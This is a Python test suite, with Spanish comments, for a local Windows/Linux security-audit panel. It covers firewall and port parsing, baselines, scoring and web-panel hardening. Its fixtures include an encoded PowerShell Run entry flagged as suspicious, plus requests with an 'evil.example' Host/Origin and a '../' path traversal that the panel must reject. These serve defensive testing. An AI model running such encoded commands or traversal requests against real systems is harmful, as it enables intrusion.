        findings, _ = _win_findings(ns, tl, baseline_raw={"expected_public_tcp_processes": ["steam.exe"]})
        self.assertEqual(len([f for f in findings if f["sev"] == "alta"]), 1)

    def test_multicast_ports_by_other_apps_are_not_impostors(self) -> None:
        ns = (
            "  UDP    0.0.0.0:1900           *:*                                    8200\n"
            "  UDP    0.0.0.0:3702           *:*                                    8200\n"
        )
        tl = WIN11_FRESH_TASKLIST + '"mDNSResponder.exe","8200","Services","0","3,000 K"\n'
        findings, _ = _win_findings(ns, tl)
        self.assertFalse(any("proceso inesperado" in f["title"] for f in findings))
        findings_b, _ = _win_findings(
            ns, tl, baseline_raw={"expected_public_udp_processes": ["mDNSResponder.exe"]}
        )
        self.assertEqual([f for f in findings_b if f["sev"] == "alta"], [])

    def test_impostor_only_counts_on_network_ports(self) -> None:
        ns = "  TCP    127.0.0.1:135          0.0.0.0:0              LISTENING       8300\n"
        tl = WIN11_FRESH_TASKLIST + '"devtool.exe","8300","Console","1","3,000 K"\n'
        findings, _ = _win_findings(ns, tl, baseline_raw={"expected_local_tcp_ports": [135]})
        self.assertEqual([f for f in findings if f["category"] == "red"], [])

    def test_smb_low_only_when_inbound_block_is_confirmed(self) -> None:
        ns = "  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4\n"
        fw = json.loads(json.dumps(ACTIVE_FIREWALL))
        fw["defaults"]["incoming"] = None
        findings, _ = _win_findings(ns, firewall=fw)
        self.assertEqual([f["sev"] for f in findings if "SMB" in f["title"]], ["media"])

    def test_ephemeral_udp_counted_apart_in_native_summary(self) -> None:
        findings, _ = _win_findings(WIN11_FRESH_NETSTAT)
        native = [f for f in findings if f["title"].startswith("Servicios de red nativos")][0]
        self.assertNotIn("udp/54321", native["msg"])
        self.assertIn("UDP efímero", native["msg"])

    def test_netsh_odd_line_does_not_overwrite_known_state(self) -> None:
        raw = (
            "Configuración de Perfil de dominio:\n"
            "Estado                                ACTIVAR\n"
            "Estado de notificación                Habilitar\n"
        )
        fw = windows.parse_netsh_profiles(raw, "ok")
        self.assertEqual(fw["profiles"][0]["state"], "on")

    def test_example_baseline_does_not_force_smb_alert(self) -> None:
        example = json.loads((REPO_ROOT / "baseline.example.json").read_text(encoding="utf-8"))
        self.assertNotIn("expect_smb_disabled", example)


def _netsh_real(states: tuple[str, str, str] = ("ACTIVAR", "ACTIVAR", "ACTIVAR")) -> str:
    """Salida real de netsh en un Windows 11 en español (prueba del 2027-01-02)."""
    block = (
        "\n{header}\n"
        "----------------------------------------------------------------------\n"
        "Estado                                {state}\n"
        "Directiva de firewall                 BlockInbound,AllowOutbound\n"
        "LocalFirewallRules                    N/A (solo almacén de GPO)\n"
        "LocalConSecRules                      N/A (solo almacén de GPO)\n"
        "InboundUserNotification               Habilitar\n"
        "RemoteManagement                      Deshabilitar\n"
        "UnicastResponseToMulticast            Habilitar\n"
        "\n"
        "Registro:\n"
        "LogAllowedConnections                 Deshabilitar\n"
        "LogDroppedConnections                 Deshabilitar\n"
        "FileName                              %systemroot%\\system32\\LogFiles\\Firewall\\pfirewall.log\n"
        "MaxFileSize                           4096\n"
    )
    headers = (
        "Configuración de Perfil de dominio:",
        "Configuración de Perfil privado:",
        "Configuración de Perfil público:",
    )
    return "".join(block.format(header=h, state=st) for h, st in zip(headers, states)) + "Aceptar\n"


NETSH_RULE_REAL = (
    "\nNombre de regla:                      claude.exe\n"
    "----------------------------------------------------------------------\n"
    "Habilitada:                           Sí\n"
    "Dirección:                            Dentro\n"
    "Perfiles:                             Privada\n"
    "Agrupamiento:\n"
    "LocalIP:                              Cualquiera\n"
    "RemoteIP:                             Cualquiera\n"
    "Protocolo:                            UDP\n"
    "LocalPort:                            Cualquiera\n"
    "RemotePort:                           Cualquiera\n"
    "Cruce seguro del perímetro:          Aplazar a usuario\n"
    "Acción:                               Permitir\n"
)


def _as_misdecoded(text: str, real_enc: str, read_as: str = "cp1252") -> str:
    """Simula bytes en `real_enc` leídos con otra codificación (lo que pasaba con text=True)."""
    return text.encode(real_enc).decode(read_as, errors="replace")


class TestWindowsRealOutputs(unittest.TestCase):
    """Casos sacados de la prueba en un Windows 11 real en español."""

    def test_decode_console_bytes(self) -> None:
        txt = "Configuración de Perfil público:\nHabilitada: Sí\n"
        self.assertEqual(windows.decode_console_bytes(txt.encode("utf-8"), oem="cp850"), txt)
        self.assertEqual(windows.decode_console_bytes(txt.encode("cp850"), oem="cp850"), txt)
        self.assertEqual(windows.decode_console_bytes(b"", oem="cp850"), "")
        self.assertEqual(windows.decode_console_bytes("ya es texto", oem="cp850"), "ya es texto")

    def test_runner_decodes_utf8_output(self) -> None:
        raw = _netsh_real().encode("utf-8")

        def fake_subprocess_run(argv: list[str], **kw: object) -> subprocess.CompletedProcess:
            self.assertNotIn("text", kw)
            return subprocess.CompletedProcess(argv, 0, raw, b"")

        runner = windows.WindowsRunner(is_admin=False)
        with mock.patch.object(windows.subprocess, "run", fake_subprocess_run):
            out, state = runner.run(["netsh", "advfirewall", "show", "allprofiles"])
        self.assertEqual(state, "ok")
        self.assertIn("Perfil público", out)

    def test_netsh_real_output_in_every_encoding(self) -> None:
        cases = {
            "utf8-ok": _netsh_real(),
            "utf8-leido-cp1252": _as_misdecoded(_netsh_real(), "utf-8"),
            "utf8-leido-cp850": _as_misdecoded(_netsh_real(), "utf-8", "cp850"),
            "cp850-leido-cp1252": _as_misdecoded(_netsh_real(), "cp850"),
        }
        for name, raw in cases.items():
            fw = windows.parse_netsh_profiles(raw, "ok")
            self.assertEqual([p["key"] for p in fw["profiles"]], ["domain", "private", "public"], name)
            self.assertEqual(fw["status"], "active", name)

    def test_netsh_each_profile_off_is_detected(self) -> None:
        for idx in range(3):
            states = ["ACTIVAR"] * 3
            states[idx] = "DESACTIVAR"
            raw = _as_misdecoded(_netsh_real(tuple(states)), "utf-8")
            fw = windows.parse_netsh_profiles(raw, "ok")
            got = [p["state"] for p in fw["profiles"]]
            expected = ["on"] * 3
            expected[idx] = "off"
            self.assertEqual(got, expected, f"perfil {idx}")
            self.assertEqual(fw["status"], "partial")

    def test_unknown_profile_header_does_not_leak_into_previous(self) -> None:
        raw = (
            "Configuración de Perfil privado:\nEstado                                ACTIVAR\n"
            "Configuración de Perfil xyzzy:\nEstado                                DESACTIVAR\n"
        )
        fw = windows.parse_netsh_profiles(raw, "ok")
        self.assertEqual([p["state"] for p in fw["profiles"]], ["on"])
        self.assertNotEqual(fw["status"], "active")

    def test_missing_profiles_are_never_active(self) -> None:
        raw = "Configuración de Perfil de dominio:\nEstado                                ACTIVAR\n"
        fw = windows.parse_netsh_profiles(raw, "ok")
        self.assertNotEqual(fw["status"], "active")
        fw_ps = windows.parse_ps_firewall_json('{"Name":"Public","Enabled":1,"In":4,"Out":2}', "ok")
        self.assertNotEqual(fw_ps["status"], "active")

    def test_powershell_real_json_numeric_and_text(self) -> None:
        numeric = (
            '[{"Name":"Domain","Enabled":1,"In":4,"Out":2},'
            '{"Name":"Private","Enabled":1,"In":4,"Out":2},'
            '{"Name":"Public","Enabled":1,"In":4,"Out":2}]'
        )
        text = (
            '[{"Name":"Domain","Enabled":"True","In":"Block","Out":"Allow"},'
            '{"Name":"Private","Enabled":"True","In":"Block","Out":"Allow"},'
            '{"Name":"Public","Enabled":"True","In":"Block","Out":"Allow"}]'
        )
        for raw in (numeric, text):
            fw = windows.parse_ps_firewall_json(raw, "ok")
            self.assertEqual(fw["status"], "active")
            self.assertEqual(fw["defaults"]["incoming"], "deny")
            self.assertEqual(fw["defaults"]["outgoing"], "allow")

    def test_real_inbound_rule_in_every_encoding(self) -> None:
        for name, raw in {
            "utf8-ok": NETSH_RULE_REAL,
            "utf8-leido-cp1252": _as_misdecoded(NETSH_RULE_REAL, "utf-8"),
            "cp850-leido-cp1252": _as_misdecoded(NETSH_RULE_REAL, "cp850"),
        }.items():
            rules, total = windows.parse_netsh_inbound_rules(raw)
            self.assertEqual(total, 1, name)
            self.assertEqual(rules[0]["comment"], "claude.exe", name)

    def test_running_services_command_and_spanish_label(self) -> None:
        calls: list[list[str]] = []

        class FakeRunner:
            skipped: list[str] = []
            errors: list[str] = []

            def __init__(self, out: tuple[str | None, str]) -> None:
                self.out = out

            def run(self, argv: list[str], **_kw: object) -> tuple[str | None, str]:
                calls.append(argv)
                return self.out

        es = "NOMBRE_SERVICIO: Dhcp\nNOMBRE_MOSTRAR: Cliente DHCP\nNOMBRE_SERVICIO: Dnscache\n"
        self.assertEqual(windows.collect_running_services(FakeRunner((es, "ok"))), 2)
        self.assertNotIn("state=", calls[-1])
        self.assertEqual(windows.collect_running_services(FakeRunner(("SERVICE_NAME: A\n", "ok"))), 1)
        self.assertIsNone(windows.collect_running_services(FakeRunner((None, "skipped"))))

    def test_powershell_json_with_bom(self) -> None:
        raw = "\ufeff" + '[{"Name":"Domain","Enabled":"True","In":"Block","Out":"Allow"}]'
        self.assertTrue(windows.parse_ps_firewall_json(raw, "ok")["checked"])
        self.assertEqual(windows.decode_console_bytes(b"\xef\xbb\xbf{}", oem="cp850"), "{}")

    def test_real_ports_are_native_or_low(self) -> None:
        ns = (
            "  UDP    0.0.0.0:2177           *:*                                    1300\n"
            "  UDP    0.0.0.0:3702           *:*                                    8400\n"
            "  UDP    0.0.0.0:50323          *:*                                    8400\n"
            "  UDP    0.0.0.0:53083          *:*                                    8500\n"
            "  UDP    0.0.0.0:53084          *:*                                    8500\n"
            "  UDP    0.0.0.0:64381          *:*                                    4120\n"
        )
        tl = WIN11_FRESH_TASKLIST + (
            '"dasHost.exe","8400","Services","0","3,000 K"\n'
            '"claude.exe","8500","Console","1","90,000 K"\n'
        )
        findings, lst = _win_findings(ns, tl)
        by_port = {r["port"]: r for r in lst}
        for port in (2177, 3702, 50323):
            self.assertEqual(by_port[port]["system"], "system", port)
        self.assertEqual([f for f in findings if f["sev"] == "alta"], [])
        dyn = [f for f in findings if "UDP dinámico" in f["title"]]
        # Un aviso por programa (claude.exe y msedge.exe), no uno por puerto.
        self.assertEqual(sorted(f["sev"] for f in dyn), ["baja", "baja"])
        self.assertTrue(any("53083" in f["msg"] and "53084" in f["msg"] for f in dyn))

    def test_outbound_connections_grouped_by_process_and_accepted_by_baseline(self) -> None:
        ns = "".join(
            f"  TCP    192.168.1.50:{50000 + i}     203.0.113.{i}:443       ESTABLISHED     8500\n"
            for i in range(7)
        ) + "  TCP    192.168.1.50:51000     198.51.100.9:443       ESTABLISHED     1300\n"
        tl = WIN11_FRESH_TASKLIST + '"claude.exe","8500","Console","1","90,000 K"\n'
        findings, _ = _win_findings(ns, tl, baseline_raw={})
        conns = [f for f in findings if f["title"].startswith("Conexiones salientes a IP no habituales")]
        self.assertEqual(len(conns), 2)
        self.assertTrue(any("claude.exe" in f["title"] and "7" in f["title"] for f in conns))

        findings_b, _ = _win_findings(ns, tl, baseline_raw={"expected_outbound_processes": ["claude.exe"]})
        conns_b = [f for f in findings_b if f["title"].startswith("Conexiones salientes")]
        self.assertEqual(len(conns_b), 1)
        self.assertIn("svchost.exe", conns_b[0]["title"])


class TestWindowsWithoutBaseline(unittest.TestCase):
    """Sin línea base el panel no sabe qué es nuevo: lo no sospechoso se agrupa en bajas."""

    def _findings(self, baseline_raw: dict | None) -> list[dict]:
        run_entries = [
            {"hive": "HKCU", "key": "Run", "name": f"App{i}", "command": rf"C:\Program Files\App{i}\app.exe", "suspicious": False, "known": False}
            for i in range(14)
        ] + [
            {"hive": "HKCU", "key": "Run", "name": "Evil", "command": "powershell -enc SQBFAFgA", "suspicious": True, "known": False}
        ]
        tasks = [
            {"name": f"\\Vendor\\Tarea{i}", "command": "C:\\x.exe", "run_as": "u", "suspicious": False, "known": False}
            for i in range(17)
        ]
        ns = "".join(
            f"  TCP    192.168.1.50:{50000 + i}     203.0.113.{i}:443       ESTABLISHED     {8500 + (i % 3)}\n"
            for i in range(9)
        ) + "  TCP    127.0.0.1:13508        0.0.0.0:0              LISTENING       8500\n"
        tl = WIN11_FRESH_TASKLIST + (
            '"claude.exe","8500","Console","1","9,000 K"\n'
            '"RadeonSoftware.exe","8501","Console","1","9,000 K"\n'
            '"explorer.exe","8502","Console","1","9,000 K"\n'
        )
        pid_map, _ = windows.parse_tasklist_csv(tl)
        base = common.normalize_baseline(baseline_raw or {})
        lst, est = windows.parse_netstat_ano(ns, pid_map, base, panel_port=8765)
        return windows.build_findings(
            baseline=base,
            baseline_meta={"loaded": baseline_raw is not None, "path": "x", "explicit_keys": sorted(baseline_raw or {})},
            lst=lst,
            est=est,
            remote_access=windows.build_remote_access_summary(lst),
            firewall=ACTIVE_FIREWALL,
            defender={"checked": False},
            files_info={"run_entries": run_entries, "autostart": [], "autostart_extra": ["raro.lnk"], "scheduled_tasks": tasks},
            updates={"checked": False, "upgradable": None, "list": []},
            skipped=[],
            errors=[],
        )

    def test_unreviewed_items_are_grouped_as_low(self) -> None:
        findings = self._findings(None)
        titles = {f["title"]: f for f in findings}
        run = [f for f in findings if f["title"].startswith("14 programas de inicio sin revisar")]
        tasks = [f for f in findings if f["title"].startswith("17 tareas programadas sin revisar")]
        startup = [f for f in findings if f["title"].startswith("1 archivo(s) en la carpeta Inicio sin revisar")]
        conns = [f for f in findings if f["title"].startswith("Conexiones de 3 programa(s) a IP no habituales")]
        for group in (run, tasks, startup, conns):
            self.assertEqual(len(group), 1, list(titles))
            self.assertEqual(group[0]["sev"], "baja")
        self.assertIn("App0", run[0]["msg"])
        # Lo sospechoso sigue siendo alta, con o sin línea base.
        self.assertEqual([f["title"] for f in findings if f["sev"] == "alta"], [
            "Entrada sospechosa en Registro (HKCU\\Run): Evil"
        ])
        # Puerto local de un programa: baja sin línea base.
        local = [f for f in findings if f["title"].startswith("Puerto local fuera de línea base")]
        self.assertEqual([f["sev"] for f in local], ["baja"])
        self.assertEqual([f for f in findings if f["sev"] == "media"], [])

    def test_with_baseline_items_are_individual_medium(self) -> None:
        findings = self._findings({})
        self.assertEqual(len([f for f in findings if f["title"].startswith("Entrada nueva en Registro")]), 14)
        self.assertEqual(len([f for f in findings if f["title"].startswith("Tarea programada activa fuera")]), 17)


class TestWingetOptional(unittest.TestCase):
    def test_collector_and_panel_flags(self) -> None:
        import collector  # noqa: PLC0415

        self.assertFalse(collector.parse_args([]).check_updates)
        self.assertTrue(collector.parse_args(["--check-updates"]).check_updates)
        self.assertTrue(panel.parse_args(["--check-updates"]).check_updates)

        ctx = panel.PanelContext(port=8799, output_dir="/nonexistent", baseline=None, demo=False, check_updates=True)
        seen: list[list[str]] = []

        def fake_run(cmd: list[str], **_kw: object) -> subprocess.CompletedProcess:
            seen.append(cmd)
            return subprocess.CompletedProcess(cmd, 0, "ok", "")

        with mock.patch.object(panel.subprocess, "run", fake_run):
            ctx._run_collector_worker()
        self.assertIn("--check-updates", seen[0])

    def test_winget_runs_only_when_requested(self) -> None:
        calls: list[list[str]] = []

        class R:
            skipped: list[str] = []

            def run(self, argv: list[str], **_kw: object) -> tuple[str | None, str]:
                calls.append(argv)
                return "", "ok"

        with mock.patch.object(windows.shutil, "which", return_value="winget"):
            off = windows.collect_updates(R(), check_updates=False)
            self.assertEqual(calls, [])
            self.assertFalse(off["checked"])
            self.assertTrue(off["optional"])
            on = windows.collect_updates(R(), check_updates=True)
        self.assertEqual(calls[0][0], "winget")
        self.assertTrue(on["checked"])


class TestScoreCategoryCap(unittest.TestCase):
    def test_category_deduction_is_capped(self) -> None:
        def f(sev: str, cat: str) -> dict:
            return {"sev": sev, "category": cat, "title": "t", "msg": "m"}

        # Recuentos reales con línea base: 24 medias de red y 2 bajas.
        with_base = [f("media", "red")] * 24 + [f("baja", "ssh"), f("baja", "paquetes")]
        score_base = common.compute_health_score(with_base, [], [])
        self.assertEqual(score_base, 100 - common.CATEGORY_CAP - 3 - 3)

        # Sin línea base, equipo real tras los arreglos: las 11 altas de entonces son ahora
        # nativas o UDP dinámicos (bajas); 9 programas con conexiones y 2 puertos locales
        # (medias de red), 14 entradas Run + 17 tareas (medias de persistencia), 2 bajas.
        without = (
            [f("media", "red")] * 11
            + [f("baja", "red")] * 3
            + [f("media", "persistencia")] * 31
            + [f("baja", "ssh"), f("baja", "paquetes")]
        )
        score_without = common.compute_health_score(without, [], [])
        self.assertGreater(score_without, 0)
        self.assertGreater(score_base, score_without)

        # Una sola alta sigue restando lo mismo que antes.
        self.assertEqual(common.compute_health_score([f("alta", "firewall")], [], []), 72)

        # Las altas no tienen tope: una alta tras una categoría llena de avisos sigue restando 28.
        full_red = [f("media", "red")] * 10
        self.assertEqual(
            common.compute_health_score(full_red + [f("alta", "red")], [], []),
            common.compute_health_score(full_red, [], []) - 28,
        )

    def test_js_weights_are_guarded(self) -> None:
        js = (REPO_ROOT / "web" / "app.js").read_text(encoding="utf-8")
        self.assertIn("Object.prototype.hasOwnProperty.call(SEVERITY_WEIGHTS", js)

    def test_js_formula_matches_python(self) -> None:
        js = (REPO_ROOT / "web" / "app.js").read_text(encoding="utf-8")
        self.assertIn(f"const CATEGORY_CAP = {common.CATEGORY_CAP};", js)


class TestWindowsInitBaseline(unittest.TestCase):
    NETSTAT = (
        "  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       1100\n"
        "  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4\n"
        "  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       1300\n"
        "  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1300\n"
        "  TCP    0.0.0.0:50123          0.0.0.0:0              LISTENING       5000\n"
        "  TCP    0.0.0.0:8080           0.0.0.0:0              LISTENING       5100\n"
        "  TCP    0.0.0.0:6000           0.0.0.0:0              LISTENING       5200\n"
        "  UDP    0.0.0.0:5353           *:*                                    1300\n"
        "  UDP    0.0.0.0:60000          *:*                                    1300\n"
        "  UDP    0.0.0.0:9999           *:*                                    5300\n"
        "  UDP    0.0.0.0:53083          *:*                                    5300\n"
        "  TCP    192.168.1.50:50001     203.0.113.7:443        ESTABLISHED     5100\n"
        "  TCP    192.168.1.50:50002     203.0.113.8:443        ESTABLISHED     1300\n"
    )
    TASKLIST = WIN11_FRESH_TASKLIST + (
        '"app.exe","5000","Console","1","5,000 K"\n'
        '"node.exe","5100","Console","1","5,000 K"\n'
        '"juego.exe","5300","Console","1","5,000 K"\n'
    )

    def _run_init(self, netstat: str) -> tuple[dict, str]:
        tmp = Path(tempfile.mkdtemp(prefix="lap-win-init-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        target = tmp / "baseline.json"

        def fake_run(_self: object, argv: list[str], **_kw: object) -> tuple[str | None, str]:
            if argv[0] == "tasklist":
                return self.TASKLIST, "ok"
            if argv[0] == "netstat":
                return netstat, "ok"
            return None, "skipped"

        out = io.StringIO()
        with (
            mock.patch.object(windows.WindowsRunner, "run", fake_run),
            mock.patch.object(windows, "collect_registry_run_entries", return_value=[]),
            mock.patch.object(windows, "collect_startup_folder", return_value=([], [])),
            mock.patch.object(windows, "write_private_json", lambda path, data, **_kw: Path(path).write_text(json.dumps(data), encoding="utf-8")),
            mock.patch("sys.stdout", out),
        ):
            rc = windows.init_baseline(baseline_path=str(target), panel_port=8765, force=False)
        self.assertEqual(rc, 0)
        return json.loads(target.read_text(encoding="utf-8")), out.getvalue()

    def test_init_baseline_does_not_silently_accept_remote_access(self) -> None:
        gen, out = self._run_init(self.NETSTAT)
        # RDP activo: no se acepta en silencio; se avisa.
        self.assertTrue(gen["expect_rdp_disabled"])
        self.assertIn("RDP", out)
        # SMB activo de serie: no se fija nada (queda el trato graduado) y se avisa.
        self.assertNotIn("expect_smb_disabled", gen)
        self.assertIn("SMB", out)

    def test_init_baseline_skips_native_and_dynamic_ports(self) -> None:
        gen, out = self._run_init(self.NETSTAT)
        # 135 y 49666 son nativos (cubiertos por la tabla); 50123 está en el rango dinámico.
        self.assertEqual(gen["expected_public_tcp_ports"], [6000, 8080])
        self.assertIn("50123", out)
        # El proceso de un puerto dinámico de terceros sí se guarda (el puerto cambia).
        self.assertEqual(gen["expected_public_tcp_processes"], ["app.exe"])
        # UDP: ni los nativos ni los efímeros de svchost; sí el del juego.
        self.assertEqual(gen["expected_public_udp_ports"], [9999])
        self.assertFalse(any(p >= 49152 for p in gen["expected_public_udp_ports"]))
        # Nunca se exime por un nombre genérico del sistema.
        self.assertEqual(gen["expected_public_udp_processes"], ["juego.exe"])

    def test_init_baseline_records_outbound_processes_but_not_generic(self) -> None:
        gen, out = self._run_init(self.NETSTAT)
        self.assertEqual(gen["expected_outbound_processes"], ["node.exe"])
        self.assertIn("node.exe", out)

    def test_init_baseline_records_smb_disabled_when_off(self) -> None:
        ns = "\n".join(l for l in self.NETSTAT.splitlines() if ":445 " not in l and ":3389 " not in l) + "\n"
        gen, _ = self._run_init(ns)
        self.assertTrue(gen["expect_smb_disabled"])
        self.assertTrue(gen["expect_rdp_disabled"])


class TestLinuxCollector(unittest.TestCase):
    def test_linux_parsers_en_and_es(self) -> None:
        ufw_es = """Estado: activo
Registro: on (low)
Por defecto: denegar (entrante), permitir (saliente), desactivado (enrutado)

Hasta                      Acción      Desde
--                         ------      ----
22/tcp                     LIMIT IN    Anywhere                   # SSH
5353/udp                   ALLOW IN    192.168.1.0/24             # mDNS
"""
        u = linux.parse_ufw(ufw_es, "ok")
        self.assertEqual(u["status"], "active")
        self.assertEqual(u["defaults"]["incoming"], "deny")
        self.assertEqual(u["defaults"]["outgoing"], "allow")
        self.assertEqual(len(u["rules"]), 2)

        apt_es = "Listing...\nopenssl/noble-security 3.0.13-2 amd64 [actualizable desde: 3.0.13-1]\n"
        ap = linux.parse_apt_upgradable(apt_es)
        self.assertEqual(ap["upgradable"], 1)
        self.assertEqual(ap["list"][0]["name"], "openssl")

        f2b_raw = "Status for the jail: sshd\n|- Filter\n|  |- Currently failed:\t2\n|  |- Total failed:\t9\n`- Actions\n   |- Currently banned:\t1\n   |- Total banned:\t3\n   `- Banned IP list:\t198.51.100.5\n"
        fb = linux.parse_fail2ban(f2b_raw, "ok")
        self.assertTrue(fb["active"])
        self.assertEqual(fb["banned_ips"], ["198.51.100.5"])

    @unittest.skipIf(os.name == "nt", "Prueba end-to-end de permisos POSIX 0700/0600")
    def test_collector_isolated_mode_end_to_end(self) -> None:
        tmp = Path(tempfile.mkdtemp(prefix="lap-ut-"))
        try:
            bpath = tmp / "cfg" / "baseline.json"
            odir = tmp / "reports"
            r1 = subprocess.run(
                [sys.executable, "-I", str(SRC_DIR / "collector.py"), "--init-baseline", "--baseline", str(bpath)],
                capture_output=True, text=True, check=False,
            )
            self.assertEqual(r1.returncode, 0, r1.stderr + r1.stdout)
            self.assertEqual(stat.S_IMODE(bpath.stat().st_mode), 0o600)
            self.assertEqual(stat.S_IMODE(bpath.parent.stat().st_mode), 0o700)

            r2 = subprocess.run(
                [sys.executable, "-I", str(SRC_DIR / "collector.py"), "--baseline", str(bpath), "--output-dir", str(odir)],
                capture_output=True, text=True, check=False,
            )
            self.assertEqual(r2.returncode, 0, r2.stderr + r2.stdout)
            latest = odir / "latest.json"
            self.assertTrue(latest.exists())
            self.assertEqual(stat.S_IMODE(latest.stat().st_mode), 0o600)
            rep = json.loads(latest.read_text(encoding="utf-8"))
            self.assertEqual(rep["os"], "linux")
            self.assertIsInstance(rep["score"], int)
            self.assertTrue(0 <= rep["score"] <= 100)
            self.assertIn("os_detail", rep)
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class TestPanelHardeningAndPrivacy(unittest.TestCase):
    def test_panel_refuses_elevated_linux_and_windows(self) -> None:
        with mock.patch.object(panel, "is_elevated", return_value=True):
            with mock.patch.object(panel, "is_windows", return_value=False):
                with self.assertRaises(SystemExit) as ctx:
                    panel.main(["--demo", "--no-browser"])
                self.assertIn("root", str(ctx.exception).lower())

            with mock.patch.object(panel, "is_elevated", return_value=True):
                with mock.patch.object(panel, "is_windows", return_value=True):
                    with self.assertRaises(SystemExit) as ctx2:
                        panel.main(["--demo", "--no-browser"])
                    self.assertIn("administrador", str(ctx2.exception).lower())

    @unittest.skipIf(common.is_elevated(), "El panel se niega a arrancar como root/Administrador (p. ej. runners de CI en Windows)")
    def test_panel_demo_security_and_multi_os_api(self) -> None:
        port = 18775
        srv = subprocess.Popen(
            [sys.executable, "-I", str(SRC_DIR / "panel.py"), "--demo", "--port", str(port), "--no-browser"],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True,
        )
        try:
            body = ""
            resp = None
            for _ in range(30):
                conn = http.client.HTTPConnection("127.0.0.1", port, timeout=2)
                try:
                    conn.request("GET", "/", headers={"Host": f"127.0.0.1:{port}"})
                    resp = conn.getresponse()
                    body = resp.read().decode("utf-8")
                    break
                except OSError:
                    time.sleep(0.15)
                finally:
                    conn.close()
            assert resp is not None
            self.assertEqual(resp.status, 200)
            hdrs = {k.lower(): v for k, v in resp.getheaders()}
            self.assertEqual(hdrs.get("x-frame-options"), "DENY")
            self.assertEqual(hdrs.get("x-content-type-options"), "nosniff")
            self.assertEqual(hdrs.get("cache-control"), "no-store")
            self.assertNotIn("unsafe-inline", hdrs.get("content-security-policy", ""))
            m_tok = re.search(r'<meta name="audit-session-token" content="([^"]+)">', body)
            self.assertIsNotNone(m_tok)
            token = m_tok.group(1)

            def req(method: str, path: str, host: str = f"127.0.0.1:{port}", extra: dict[str, str] | None = None) -> tuple[int, bytes]:
                c = http.client.HTTPConnection("127.0.0.1", port, timeout=3)
                try:
                    h = {"Host": host}
                    if extra:
                        h.update(extra)
                    c.request(method, path, headers=h)
                    r = c.getresponse()
                    return r.status, r.read()
                finally:
                    c.close()

            # DNS rebinding, Origin, token enforcement
            self.assertEqual(req("GET", "/", host=f"evil.example:{port}")[0], 403)
            self.assertEqual(req("GET", "/api/history", extra={"X-Token": token, "Origin": "http://evil.example"})[0], 403)
            self.assertEqual(req("GET", "/api/history")[0], 403)
            self.assertEqual(req("GET", "/api/history", extra={"X-Token": "bad"})[0], 403)

            # Multi-OS demo history
            st_lin, raw_lin = req("GET", "/api/history?os=linux", extra={"X-Token": token})
            st_win, raw_win = req("GET", "/api/history?os=windows", extra={"X-Token": token})
            self.assertEqual(st_lin, 200)
            self.assertEqual(st_win, 200)
            hist_lin = json.loads(raw_lin)
            hist_win = json.loads(raw_win)
            self.assertEqual(len(hist_lin), 6)
            self.assertEqual(len(hist_win), 7)
            self.assertEqual(hist_win[0]["os"], "windows")

            # parse_qs report fetch + path traversal block
            st_rep, raw_rep = req("GET", f"/api/report?x=1&f={hist_win[0]['file']}", extra={"X-Token": token})
            self.assertEqual(st_rep, 200)
            self.assertEqual(json.loads(raw_rep)["os"], "windows")
            self.assertEqual(req("GET", "/api/report?f=../panel.py", extra={"X-Token": token})[0], 404)

            # Simulated Windows demo run
            st_run, _ = req("POST", "/api/run?os=windows", extra={"X-Token": token})
            self.assertEqual(st_run, 202)
            for _ in range(30):
                _, raw_st = req("GET", "/api/status", extra={"X-Token": token})
                if not json.loads(raw_st)["running"]:
                    break
                time.sleep(0.15)
            _, raw_win2 = req("GET", "/api/history?os=windows", extra={"X-Token": token})
            self.assertEqual(len(json.loads(raw_win2)), 8)
        finally:
            srv.terminate()
            srv.wait(timeout=5)
            if srv.stdout:
                srv.stdout.close()
            if srv.stderr:
                srv.stderr.close()

    def test_frontend_csp_and_privacy_zero_leaks(self) -> None:
        for rel in ("web/index.html", "web/styles.css", "web/app.js"):
            txt = (REPO_ROOT / rel).read_text(encoding="utf-8")
            self.assertIsNone(re.search(r'\bstyle\s*=\s*["\']', txt, re.I), f"style= inline en {rel}")
            self.assertIsNone(re.search(r'\bon(click|change|input|load|submit)\s*=\s*["\']', txt, re.I), f"on*= inline en {rel}")
            self.assertIsNone(re.search(r"https?://(cdn|fonts|unpkg|jsdelivr|cdnjs)", txt, re.I), f"CDN externo en {rel}")

        # Verify local machine username and hostname never appear in tracked files
        local_sensitive = [
            s for s in (os.environ.get("USER", ""), os.environ.get("USERNAME", ""), socket.gethostname())
            if s and len(s) >= 3
        ]
        leaks = []
        for path in sorted(REPO_ROOT.rglob("*")):
            if not path.is_file():
                continue
            rel = path.relative_to(REPO_ROOT).as_posix()
            if rel.startswith((".git/", "legacy_ref/", "__pycache__/")) or "/__pycache__/" in rel:
                continue
            txt = path.read_text(encoding="utf-8", errors="ignore")
            for needle in local_sensitive:
                if re.search(rf"(?<![a-z0-9]){re.escape(needle)}(?![a-z0-9])", txt, re.I):
                    leaks.append((rel, needle))
        self.assertEqual(leaks, [], f"Datos locales detectados en archivos rastreados: {leaks}")

        # Verify demo-data.json uses only loopback, RFC1918, link-local, or RFC 5737 TEST-NET IPs
        demo_txt = (REPO_ROOT / "web" / "demo-data.json").read_text(encoding="utf-8")
        allowed_ipv4_prefixes = ("0.0.0.0", "127.", "10.", "192.168.", "192.0.2.", "198.51.100.", "203.0.113.")
        for ip in set(re.findall(r"\b\d{1,3}(?:\.\d{1,3}){3}\b", demo_txt)):
            if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip):
                # Skip version numbers like 10.0.26100 or 3.0.13
                octets = [int(x) for x in ip.split(".")]
                if any(o > 255 for o in octets):
                    continue
                if ip.startswith(("3.0.", "6.8.", "24.2.", "22.13.", "22.14.", "1.97.", "1.98.", "2.47.", "2.48.", "3.12.", "2.0.", "3.8.", "8.5.")):
                    continue
                self.assertTrue(
                    ip.startswith(allowed_ipv4_prefixes),
                    f"IP no sanitizada detectada en demo-data.json: {ip}",
                )


if __name__ == "__main__":
    unittest.main()
